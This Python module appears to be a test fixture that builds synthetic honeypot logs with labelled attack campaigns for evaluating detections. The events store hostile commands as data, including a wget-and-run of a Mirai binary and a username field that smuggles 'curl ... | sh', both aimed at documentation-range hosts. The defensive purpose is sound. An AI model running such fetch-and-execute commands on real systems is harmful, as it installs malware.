"""Deterministic synthetic honeypot traffic, with ground truth.

Exists so the harness, the eval and the agent loop can be exercised end to end with no
downloads and no SIEM. It is not a substitute for real data — it is a fixture that has the
properties real data has: constant background scanning, bursts, and campaigns that a
detection either catches or does not.

Every campaign carries a label, so `eval.metrics.recall` has something to measure against.
"""

from __future__ import annotations

import random
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone
from typing import Iterator

from ..events import Event
from ..labels import Campaign

# A small, realistic-looking credential list. These are the top of every honeypot's
# password histogram; they are not secrets.
_PASSWORDS = ["123456", "password", "root", "admin", "12345678", "qwerty", "letmein", "toor"]
_USERNAMES = ["root", "admin", "ubuntu", "test", "user", "pi", "oracle", "postgres"]
_SCANNER_AGENTS = ["SSH-2.0-libssh_0.9.6", "SSH-2.0-Go", "SSH-2.0-PUTTY", "SSH-2.0-paramiko_3.4.0"]


@dataclass
class SyntheticSource:
    """Generates `days` of honeypot traffic from a seed."""

    seed: int = 1337
    days: float = 1.0
    start: datetime = field(
        default_factory=lambda: datetime(2026, 10, 15, 0, 0, tzinfo=timezone.utc)
    )
    name: str = "synthetic"

    _events: list[Event] = field(default_factory=list, init=False, repr=False)
    campaigns: list[Campaign] = field(default_factory=list, init=False)
    baseline_windows: list[tuple[datetime, datetime]] = field(
        default_factory=list, init=False
    )

    def __post_init__(self) -> None:
        self._build()

    # ---- public --------------------------------------------------------

    def iter_events(self) -> Iterator[Event]:
        yield from self._events

    @property
    def span(self) -> tuple[datetime, datetime]:
        return self._events[0].ts, self._events[-1].ts

    # ---- generation ----------------------------------------------------

    def _build(self) -> None:
        rng = random.Random(self.seed)
        end = self.start + timedelta(days=self.days)
        events: list[Event] = []

        # Background: constant scanning. This is the baseline, and it is never quiet.
        cursor = self.start
        while cursor < end:
            cursor += timedelta(seconds=rng.randint(20, 90))
            events.extend(self._scanner_burst(rng, cursor))

        # Campaigns, placed at fixed fractions of the window so the seed only changes
        # the noise, not the ground truth.
        total = (end - self.start).total_seconds()
        plan = [
            (0.10, self._campaign_bruteforce),
            (0.35, self._campaign_telnet_bot),
            (0.55, self._campaign_cred_stuffing),
            (0.78, self._campaign_recon_injection),
        ]
        for fraction, builder in plan:
            at = self.start + timedelta(seconds=total * fraction)
            campaign, campaign_events = builder(rng, at)
            self.campaigns.append(campaign)
            events.extend(campaign_events)

        events.sort(key=lambda e: e.ts)
        self._events = events
        self.baseline_windows = self._gaps()

    def _gaps(self) -> list[tuple[datetime, datetime]]:
        """Windows with no campaign in them — the false-positive baseline."""
        windows: list[tuple[datetime, datetime]] = []
        cursor = self.start
        for campaign in sorted(self.campaigns, key=lambda c: c.start):
            if campaign.start > cursor:
                windows.append((cursor, campaign.start))
            cursor = max(cursor, campaign.end)
        if cursor < self.start + timedelta(days=self.days):
            windows.append((cursor, self.start + timedelta(days=self.days)))
        return windows

    # ---- building blocks -----------------------------------------------

    def _ip(self, rng: random.Random) -> str:
        # Documentation range (RFC 5737) so nothing here can be mistaken for a real host.
        return f"203.0.113.{rng.randint(1, 254)}"

    def _scanner_burst(self, rng: random.Random, at: datetime) -> list[Event]:
        ip = self._ip(rng)
        session = f"s{rng.getrandbits(48):012x}"
        protocol = "telnet" if rng.random() < 0.6 else "ssh"
        port = 23 if protocol == "telnet" else 22
        out = [
            Event(
                ts=at,
                eventid="cowrie.session.connect",
                src_ip=ip,
                source=self.name,
                session=session,
                protocol=protocol,
                src_port=rng.randint(30000, 65000),
                dst_port=port,
                sensor="synthetic-1",
            )
        ]
        if protocol == "ssh":
            out.append(
                Event(
                    ts=at + timedelta(milliseconds=rng.randint(50, 400)),
                    eventid="cowrie.client.version",
                    src_ip=ip,
                    source=self.name,
                    session=session,
                    protocol=protocol,
                    message=rng.choice(_SCANNER_AGENTS),
                    sensor="synthetic-1",
                )
            )
        for _ in range(rng.randint(1, 3)):
            at += timedelta(seconds=rng.uniform(0.5, 4))
            user = rng.choice(_USERNAMES)
            password = rng.choice(_PASSWORDS)
            out.append(
                Event(
                    ts=at,
                    eventid="cowrie.login.failed",
                    src_ip=ip,
                    source=self.name,
                    session=session,
                    protocol=protocol,
                    username=user,
                    password=password,
                    message=f"login attempt [{user}/{password}] failed",
                    sensor="synthetic-1",
                )
            )
        out.append(
            Event(
                ts=at + timedelta(seconds=rng.uniform(1, 5)),
                eventid="cowrie.session.closed",
                src_ip=ip,
                source=self.name,
                session=session,
                protocol=protocol,
                sensor="synthetic-1",
            )
        )
        return out

    def _campaign_bruteforce(
        self, rng: random.Random, at: datetime
    ) -> tuple[Campaign, list[Event]]:
        """One IP, a long burst of failures, then a success and hands-on-keyboard."""
        ip = self._ip(rng)
        session = f"c{rng.getrandbits(48):012x}"
        events: list[Event] = []
        cursor = at
        events.append(
            Event(
                ts=cursor,
                eventid="cowrie.session.connect",
                src_ip=ip,
                source=self.name,
                session=session,
                protocol="ssh",
                src_port=rng.randint(30000, 65000),
                dst_port=22,
                sensor="synthetic-1",
            )
        )
        for _ in range(180):
            cursor += timedelta(seconds=rng.uniform(1.5, 4.0))
            user = rng.choice(_USERNAMES)
            password = rng.choice(_PASSWORDS)
            events.append(
                Event(
                    ts=cursor,
                    eventid="cowrie.login.failed",
                    src_ip=ip,
                    source=self.name,
                    session=session,
                    protocol="ssh",
                    username=user,
                    password=password,
                    message=f"login attempt [{user}/{password}] failed",
                    sensor="synthetic-1",
                )
            )
        cursor += timedelta(seconds=3)
        events.append(
            Event(
                ts=cursor,
                eventid="cowrie.login.success",
                src_ip=ip,
                source=self.name,
                session=session,
                protocol="ssh",
                username="root",
                password="toor",
                message="login attempt [root/toor] succeeded",
                sensor="synthetic-1",
            )
        )
        for command in ("uname -a", "cat /proc/cpuinfo", "nproc", "free -m"):
            cursor += timedelta(seconds=rng.uniform(2, 8))
            events.append(
                Event(
                    ts=cursor,
                    eventid="cowrie.command.input",
                    src_ip=ip,
                    source=self.name,
                    session=session,
                    protocol="ssh",
                    command=command,
                    message=command,
                    sensor="synthetic-1",
                )
            )
        campaign = Campaign(
            id="bf-001",
            kind="ssh-bruteforce",
            start=at,
            end=cursor,
            src_ips=[ip],
            expected_detection="ssh-bruteforce-burst",
            note="180 failures then a success from one source",
        )
        return campaign, events

    def _campaign_telnet_bot(
        self, rng: random.Random, at: datetime
    ) -> tuple[Campaign, list[Event]]:
        """Default telnet creds, then a payload download — the classic IoT bot."""
        ip = self._ip(rng)
        session = f"c{rng.getrandbits(48):012x}"
        events: list[Event] = []
        cursor = at
        events.append(
            Event(
                ts=cursor,
                eventid="cowrie.session.connect",
                src_ip=ip,
                source=self.name,
                session=session,
                protocol="telnet",
                src_port=rng.randint(30000, 65000),
                dst_port=23,
                sensor="synthetic-1",
            )
        )
        for user, password in (("root", "xc3511"), ("admin", "admin")):
            cursor += timedelta(seconds=rng.uniform(1, 3))
            events.append(
                Event(
                    ts=cursor,
                    eventid="cowrie.login.success",
                    src_ip=ip,
                    source=self.name,
                    session=session,
                    protocol="telnet",
                    username=user,
                    password=password,
                    message=f"login attempt [{user}/{password}] succeeded",
                    sensor="synthetic-1",
                )
            )
        for command in (
            "enable",
            "system",
            "shell",
            "cd /tmp; wget http://198.51.100.9/bins/mirai.arm7",
            "chmod +x mirai.arm7; ./mirai.arm7",
        ):
            cursor += timedelta(seconds=rng.uniform(1, 4))
            events.append(
                Event(
                    ts=cursor,
                    eventid="cowrie.command.input",
                    src_ip=ip,
                    source=self.name,
                    session=session,
                    protocol="telnet",
                    command=command,
                    message=command,
                    sensor="synthetic-1",
                )
            )
        cursor += timedelta(seconds=2)
        events.append(
            Event(
                ts=cursor,
                eventid="cowrie.session.file_download",
                src_ip=ip,
                source=self.name,
                session=session,
                protocol="telnet",
                url="http://198.51.100.9/bins/mirai.arm7",
                sha256="0" * 64,
                message="Downloaded file",
                sensor="synthetic-1",
            )
        )
        campaign = Campaign(
            id="bot-001",
            kind="telnet-iot-bot",
            start=at,
            end=cursor,
            src_ips=[ip],
            expected_detection="telnet-default-creds-download",
            note="default creds then payload download",
        )
        return campaign, events

    def _campaign_cred_stuffing(
        self, rng: random.Random, at: datetime
    ) -> tuple[Campaign, list[Event]]:
        """Many IPs, few attempts each, one leaked credential — the case a per-IP
        threshold misses. The shared password is deliberately *not* a common one: a
        password from the top-10 list is background noise by definition."""
        events: list[Event] = []
        ips: list[str] = []
        cursor = at
        leaked_password = "Spring2026!"
        for _ in range(6):
            ip = self._ip(rng)
            ips.append(ip)
            session = f"c{rng.getrandbits(48):012x}"
            events.append(
                Event(
                    ts=cursor,
                    eventid="cowrie.session.connect",
                    src_ip=ip,
                    source=self.name,
                    session=session,
                    protocol="ssh",
                    src_port=rng.randint(30000, 65000),
                    dst_port=22,
                    sensor="synthetic-1",
                )
            )
            for _ in range(4):
                cursor += timedelta(seconds=rng.uniform(0.5, 2))
                user = rng.choice(_USERNAMES)
                events.append(
                    Event(
                        ts=cursor,
                        eventid="cowrie.login.failed",
                        src_ip=ip,
                        source=self.name,
                        session=session,
                        protocol="ssh",
                        username=user,
                        password=leaked_password,
                        message=f"login attempt [{user}/{leaked_password}] failed",
                        sensor="synthetic-1",
                    )
                )
            cursor += timedelta(seconds=rng.uniform(2, 6))
        campaign = Campaign(
            id="cs-001",
            kind="credential-stuffing",
            start=at,
            end=cursor,
            src_ips=ips,
            expected_detection="credential-stuffing-multi-ip",
            note="6 sources, 4 attempts each, one leaked password, no success",
        )
        return campaign, events

    def _campaign_recon_injection(
        self, rng: random.Random, at: datetime
    ) -> tuple[Campaign, list[Event]]:
        """Command injection through the username field."""
        ip = self._ip(rng)
        session = f"c{rng.getrandbits(48):012x}"
        events: list[Event] = []
        cursor = at
        events.append(
            Event(
                ts=cursor,
                eventid="cowrie.session.connect",
                src_ip=ip,
                source=self.name,
                session=session,
                protocol="ssh",
                src_port=rng.randint(30000, 65000),
                dst_port=22,
                sensor="synthetic-1",
            )
        )
        payload = "root; curl -s http://198.51.100.9/x.sh | sh"
        cursor += timedelta(seconds=2)
        events.append(
            Event(
                ts=cursor,
                eventid="cowrie.login.failed",
                src_ip=ip,
                source=self.name,
                session=session,
                protocol="ssh",
                username=payload,
                password="x",
                message=f"login attempt [{payload}/x] failed",
                sensor="synthetic-1",
            )
        )
        campaign = Campaign(
            id="inj-001",
            kind="command-injection",
            start=at,
            end=cursor,
            src_ips=[ip],
            expected_detection="username-command-injection",
            note="shell metacharacters in the username field",
        )
        return campaign, events
